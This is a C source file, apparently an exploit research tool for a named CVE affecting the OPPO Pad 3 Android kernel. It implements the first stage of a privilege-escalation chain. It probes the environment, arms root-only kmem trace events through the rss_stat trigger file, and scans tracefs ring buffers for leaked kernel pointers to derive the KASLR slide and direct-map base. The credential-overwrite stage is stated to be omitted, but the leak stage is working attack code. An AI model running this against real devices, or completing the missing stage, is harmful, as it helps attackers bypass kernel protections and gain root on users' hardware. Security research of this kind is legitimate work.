/*
 * CVE-2026-98260 research tool for OPPO Pad 3 (OPD2405 / OP6159L1)
 * KMI: 6.1.157-android14-11
 *
 * This is an independent implementation written for this repository.  It
 * exercises the two observable halves of the bug chain:
 *
 *   1. enumeration of the kmem trace events and their record layouts
 *   2. leaking canonical kernel pointers through tracefs and deriving the
 *      KASLR slide / direct-map base from them
 *
 * The cred-write stage is NOT implemented here (see README "状态" table):
 * shipping a guess at that stage would just be a broken exploit.
 *
 * Build:
 *   aarch64-linux-android35-clang -O2 -std=gnu11 -static -o timer timer.c
 *
 * Usage:
 *   timer probe                 environment / capability report
 *   timer ids                   event ids + record layout
 *   timer leak [seconds]        leak pointers and derive slide candidates
 */

#define _GNU_SOURCE
#include <ctype.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define TRACE_DIR "/sys/kernel/tracing"
#define TRACE_ALT "/sys/kernel/debug/tracing"
#define BUF_KB    (16 * 1024)

static const char *g_trace = TRACE_DIR;

/* ------------------------------------------------------------------ util */

static int read_all(const char *path, char *buf, size_t cap)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    ssize_t n;
    size_t off = 0;

    if (fd < 0)
        return -1;
    while (off + 1 < cap) {
        n = read(fd, buf + off, cap - off - 1);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            close(fd);
            return -1;
        }
        if (n == 0)
            break;
        off += (size_t)n;
    }
    close(fd);
    buf[off] = 0;
    return (int)off;
}

static int write_str(const char *path, const char *s)
{
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    ssize_t n;

    if (fd < 0)
        return -1;
    n = write(fd, s, strlen(s));
    close(fd);
    return n == (ssize_t)strlen(s) ? 0 : -1;
}

static int exists(const char *p)
{
    struct stat st;
    return stat(p, &st) == 0;
}

static long long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void msleep(int ms)
{
    struct timespec ts = { ms / 1000, (long)(ms % 1000) * 1000000L };
    nanosleep(&ts, NULL);
}

static void die(const char *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    fprintf(stderr, "[-] ");
    vfprintf(stderr, fmt, ap);
    fprintf(stderr, "\n");
    va_end(ap);
    exit(1);
}

/* ------------------------------------------------------------ slab / env */

static int slab_object_size(const char *name)
{
    char path[256], buf[64], line[512];
    FILE *f;
    int want;

    snprintf(path, sizeof(path), "/sys/kernel/slab/%s/object_size", name);
    if (read_all(path, buf, sizeof(buf)) > 0)
        return atoi(buf);

    f = fopen("/proc/slabinfo", "re");
    if (!f)
        return -1;
    if (fgets(line, sizeof(line), f) == NULL) {
        fclose(f);
        return -1;
    }
    while (fgets(line, sizeof(line), f)) {
        char nm[128];
        unsigned active, total, obj;
        if (sscanf(line, "%127s %u %u %u", nm, &active, &total, &obj) == 4 &&
            strcmp(nm, name) == 0) {
            fclose(f);
            return (int)obj;
        }
    }
    fclose(f);
    want = 0;
    return want ? 0 : -1;
}

static const char *pick_trace_dir(void)
{
    if (exists(TRACE_DIR "/events"))
        return TRACE_DIR;
    if (exists(TRACE_ALT "/events"))
        return TRACE_ALT;
    return NULL;
}

static int trace_writable(void)
{
    static const char *files[] = {
        "/tracing_on", "/trace_marker", "/buffer_size_kb",
        "/events/kmem/rss_stat/trigger", "/events/kmem/rss_stat/enable",
        NULL
    };
    char p[512];
    int i, ok = 1;

    for (i = 0; files[i]; i++) {
        snprintf(p, sizeof(p), "%s%s", g_trace, files[i]);
        if (access(p, W_OK) != 0) {
            printf("  %-40s %s\n", files[i] + 1, "NOT writable");
            ok = 0;
        }
    }
    return ok;
}

/* ---------------------------------------------------------------- probe */

static int mode_probe(void)
{
    char buf[4096];
    int cred, task, timers;

    printf("== environment ==\n");

    if (read_all("/proc/version", buf, sizeof(buf)) > 0) {
        char *nl = strchr(buf, '\n');
        if (nl)
            *nl = 0;
        printf("  %-14s %s\n", "kernel", buf);
    }

    printf("  %-14s uid=%d\n", "identity", getuid());
    if (read_all("/proc/self/attr/current", buf, sizeof(buf)) > 0) {
        char *nl = strchr(buf, '\n');
        if (nl)
            *nl = 0;
        printf("  %-14s %s\n", "selinux", buf);
    }

    cred = slab_object_size("cred_jar");
    task = slab_object_size("task_struct");
    timers = slab_object_size("posix_timers_cache");
    printf("  %-14s cred_jar=%d task_struct=%d posix_timers_cache=%d\n",
           "slab", cred, task, timers);
    printf("  %-14s %s\n", "slab match",
           (cred == 192 && task == 4800 && timers == 264) ? "yes (192/4800/264)" : "NO");

    if (!pick_trace_dir()) {
        printf("  %-14s %s\n", "tracefs", "not mounted");
        return 1;
    }
    g_trace = pick_trace_dir();
    printf("  %-14s %s\n", "tracefs", g_trace);
    printf("  %-14s %s\n", "writable", trace_writable() ? "all four files" : "partial (see above)");

    printf("  %-14s %s\n", "btf",
           exists("/sys/kernel/btf/vmlinux") ? "present" : "absent");
    printf("  %-14s %s\n", "kallsyms",
           read_all("/proc/kallsyms", buf, sizeof(buf)) > 0 ? "readable" : "denied");

    snprintf(buf, sizeof(buf), "%s/buffer_size_kb", g_trace);
    if (read_all(buf, buf, sizeof(buf)) > 0)
        printf("  %-14s %s KB\n", "trace buffer", strtok(buf, "\n"));

    return 0;
}

/* ----------------------------------------------------------------- ids */

static int event_id(const char *ev)
{
    char path[512], buf[32];

    snprintf(path, sizeof(path), "%s/events/kmem/%s/id", g_trace, ev);
    if (read_all(path, buf, sizeof(buf)) <= 0)
        return -1;
    return atoi(buf);
}

static void dump_format(const char *ev)
{
    char path[512], line[512], buf[8192];
    FILE *f;

    snprintf(path, sizeof(path), "%s/events/kmem/%s/format", g_trace, ev);
    if (read_all(path, buf, sizeof(buf)) <= 0) {
        printf("  %-22s <no format>\n", ev);
        return;
    }
    f = fmemopen(buf, strlen(buf), "r");
    if (!f)
        return;
    while (fgets(line, sizeof(line), f)) {
        char *p = strstr(line, "field:");
        if (p) {
            char *semi = strchr(p, ';');
            if (semi)
                *semi = 0;
            printf("    %s\n", p + 6);
        }
    }
    fclose(f);
}

static int mode_ids(void)
{
    static const char *evs[] = { "rss_stat", "mm_page_alloc", "mm_page_free", NULL };
    int i, ok = 1;

    if (!pick_trace_dir())
        die("tracefs not mounted");
    g_trace = pick_trace_dir();

    printf("== kmem events ==\n");
    for (i = 0; evs[i]; i++) {
        int id = event_id(evs[i]);
        printf("  %-22s id=%d\n", evs[i], id);
        if (id < 0) {
            ok = 0;
            continue;
        }
        dump_format(evs[i]);
    }
    return ok ? 0 : 1;
}

/* ---------------------------------------------------------------- leak */

struct point {
    uint64_t addr;
    int count;
};

#define MAX_POINTS 4096

static int record_point(struct point *pts, int *n, uint64_t a)
{
    int i;

    if (a < 0xffff000000000000ULL)
        return 0;
    for (i = 0; i < *n; i++) {
        if (pts[i].addr == a) {
            pts[i].count++;
            return 1;
        }
    }
    if (*n >= MAX_POINTS)
        return 0;
    pts[*n].addr = a;
    pts[*n].count = 1;
    (*n)++;
    return 1;
}

/* ------------------------------------------------------------ raw trace */

/* Reads "offset:N; size:M" for a field out of <event>/format. */
static int fmt_field(const char *ev, const char *field, int *off, int *size)
{
    char path[512], line[1024], buf[16384];
    FILE *f;
    int hit = -1;

    snprintf(path, sizeof(path), "%s/events/kmem/%s/format", g_trace, ev);
    if (read_all(path, buf, sizeof(buf)) <= 0)
        return -1;
    f = fmemopen(buf, strlen(buf), "r");
    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f)) {
        char *p = strstr(line, "field:");
        char name[128];
        char *semi, *po, *ps;

        if (!p)
            continue;
        p += 6;
        semi = strchr(p, ';');
        if (!semi)
            continue;
        {
            size_t l = (size_t)(semi - p);
            if (l >= sizeof(name))
                l = sizeof(name) - 1;
            memcpy(name, p, l);
            name[l] = 0;
        }
        if (strcmp(name, field) != 0)
            continue;
        po = strstr(semi, "offset:");
        ps = strstr(semi, "size:");
        if (po && ps) {
            *off = atoi(po + 7);
            *size = atoi(ps + 5);
            hit = 0;
        }
    }
    fclose(f);
    return hit;
}

/*
 * Scans raw ring-buffer bytes for canonical kernel pointers.
 *
 * Record framing is `type_len:5 | time_delta:27` in the first u32, with the
 * event payload starting 4 bytes in, so a field like kmem_cache_alloc.ptr can
 * sit at a 4-byte (not necessarily 8-byte) boundary.  For a leak we do not
 * need the framing at all: kernel pointers are the only values in the range
 * 0xffff000000000000..0xffffffffffffffff.
 */
static int raw_scan(struct point *pts, int *n)
{
    char path[512];
    int cpu, found = 0;
    long cpus = sysconf(_SC_NPROCESSORS_ONLN);

    for (cpu = 0; cpu < cpus; cpu++) {
        unsigned char *data;
        ssize_t got;
        size_t off;
        int fd;

        snprintf(path, sizeof(path), "%s/per_cpu/cpu%d/trace_pipe_raw",
                 g_trace, cpu);
        fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (fd < 0)
            continue;
        data = malloc(256 * 1024);
        if (!data) {
            close(fd);
            continue;
        }
        got = read(fd, data, 256 * 1024);
        close(fd);
        if (got <= 0) {
            free(data);
            continue;
        }
        for (off = 0; off + 8 <= (size_t)got; off += 4) {
            uint64_t v;
            memcpy(&v, data + off, 8);
            if ((v >> 48) == 0xffff && (v & 0x7) == 0 &&
                (v & 0xffffffff00000000ULL) != 0xffffffff00000000ULL) {
                if (record_point(pts, n, v))
                    found++;
            }
        }
        free(data);
    }
    return found;
}

/* pull 0xffff... tokens out of the text trace (fallback when raw is denied) */
static int scan_trace(struct point *pts, int *n)
{
    char path[512], *buf;
    ssize_t got;
    int fd, hits = 0;
    char *p;

    snprintf(path, sizeof(path), "%s/trace", g_trace);
    buf = malloc(4 << 20);
    if (!buf)
        return 0;
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        free(buf);
        return 0;
    }
    got = read(fd, buf, (4 << 20) - 1);
    close(fd);
    if (got <= 0) {
        free(buf);
        return 0;
    }
    buf[got] = 0;

    for (p = buf; *p; p++) {
        if (p[0] == '0' && p[1] == 'x' &&
            p[2] == 'f' && p[3] == 'f' && p[4] == 'f' && p[5] == 'f') {
            char *end = NULL;
            uint64_t v = strtoull(p, &end, 16);
            if (end && end > p + 2 && record_point(pts, n, v))
                hits++;
            if (end)
                p = end - 1;
        }
    }
    free(buf);
    return hits;
}

static void child_noise(int rounds)
{
    int i;

    for (i = 0; i < rounds; i++) {
        void *p = mmap(NULL, 1 << 20, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p != MAP_FAILED) {
            volatile char *c = p;
            c[0] = 1;
            c[(1 << 20) - 1] = 1;
            munmap(p, 1 << 20);
        }
        /* kmalloc traffic: real kernel heap pointers show up in the trace */
        void *a = malloc(96);
        void *b = malloc(512);
        free(a);
        free(b);
        if ((i & 7) == 0)
            msleep(1);
    }
}

static int mode_leak(int seconds)
{
    char path[512];
    struct point *pts = calloc(MAX_POINTS, sizeof(*pts));
    int n = 0, i, hits = 0;
    uint64_t best_base = 0;
    int best_count = 0;
    long long deadline;

    if (!pts)
        die("oom");
    if (!pick_trace_dir())
        die("tracefs not mounted");
    g_trace = pick_trace_dir();

    snprintf(path, sizeof(path), "%s/buffer_size_kb", g_trace);
    {
        char v[32];
        snprintf(v, sizeof(v), "%d", BUF_KB);
        if (write_str(path, v) != 0)
            fprintf(stderr, "[!] cannot set buffer_size_kb\n");
    }

    /* events whose <event>/enable is root-only must be armed through the
     * rss_stat trigger file (this is what the vendor tooling does too) */
    snprintf(path, sizeof(path), "%s/events/kmem/rss_stat/trigger", g_trace);
    write_str(path,
              "enable_event:kmem:mm_page_alloc\n"
              "enable_event:kmem:mm_page_free\n"
              "enable_event:kmem:kmem_cache_alloc\n");

    snprintf(path, sizeof(path), "%s/tracing_on", g_trace);
    write_str(path, "1");
    snprintf(path, sizeof(path), "%s/trace", g_trace);
    write_str(path, "");            /* clear */

    /* generate mm activity from a few short-lived children */
    for (i = 0; i < 6; i++) {
        pid_t pid = fork();
        if (pid == 0) {
            child_noise(200);
            _exit(0);
        }
    }
    deadline = now_ms() + (long long)seconds * 1000;
    while (now_ms() < deadline) {
        hits += raw_scan(pts, &n);
        if (hits == 0)
            hits += scan_trace(pts, &n);
        if (hits > 0 && now_ms() + 200 > deadline)
            break;
        msleep(150);
    }
    while (waitpid(-1, NULL, WNOHANG) > 0)
        ;

    snprintf(path, sizeof(path), "%s/events/kmem/rss_stat/trigger", g_trace);
    write_str(path, "!enable_event:kmem:mm_page_alloc\n"
                    "!enable_event:kmem:mm_page_free\n"
                    "!enable_event:kmem:kmem_cache_alloc\n");
    snprintf(path, sizeof(path), "%s/tracing_on", g_trace);
    write_str(path, "0");

    printf("== leak ==\n");
    printf("  tokens=%d unique=%d\n", hits, n);
    if (n == 0) {
        printf("  no canonical kernel pointers in the trace window\n");
        return 1;
    }

    /* direct-map style candidates share bits >= 21 within a boot */
    for (i = 0; i < n; i++) {
        uint64_t base = pts[i].addr & ~0x1fffffULL;
        int j, c = 0;
        for (j = 0; j < n; j++)
            if ((pts[j].addr & ~0x1fffffULL) == base)
                c += pts[j].count;
        if (c > best_count) {
            best_count = c;
            best_base = base;
        }
    }
    printf("  base candidate 0x%016llx  (%d hits / %d unique)\n",
           (unsigned long long)best_base, best_count, n);
    printf("  slide candidate 0x%llx\n",
           (unsigned long long)(best_base & ~0xffffffULL));

    for (i = 0; i < n && i < 8; i++)
        printf("  ptr[%d] 0x%016llx x%d\n", i,
               (unsigned long long)pts[i].addr, pts[i].count);

    free(pts);
    return 0;
}

/* ----------------------------------------------------------------- main */

static void usage(void)
{
    printf("usage: timer <probe|ids|leak> [seconds]\n"
           "  probe        environment / slab / tracefs report\n"
           "  ids          kmem event ids and record layouts\n"
           "  leak [sec]   leak kernel pointers, derive base/slide (default 5s)\n");
}

int main(int argc, char **argv)
{
    if (argc < 2) {
        usage();
        return 2;
    }
    if (strcmp(argv[1], "probe") == 0)
        return mode_probe();
    if (strcmp(argv[1], "ids") == 0)
        return mode_ids();
    if (strcmp(argv[1], "leak") == 0)
        return mode_leak(argc > 2 ? atoi(argv[2]) : 5);

    usage();
    return 2;
}
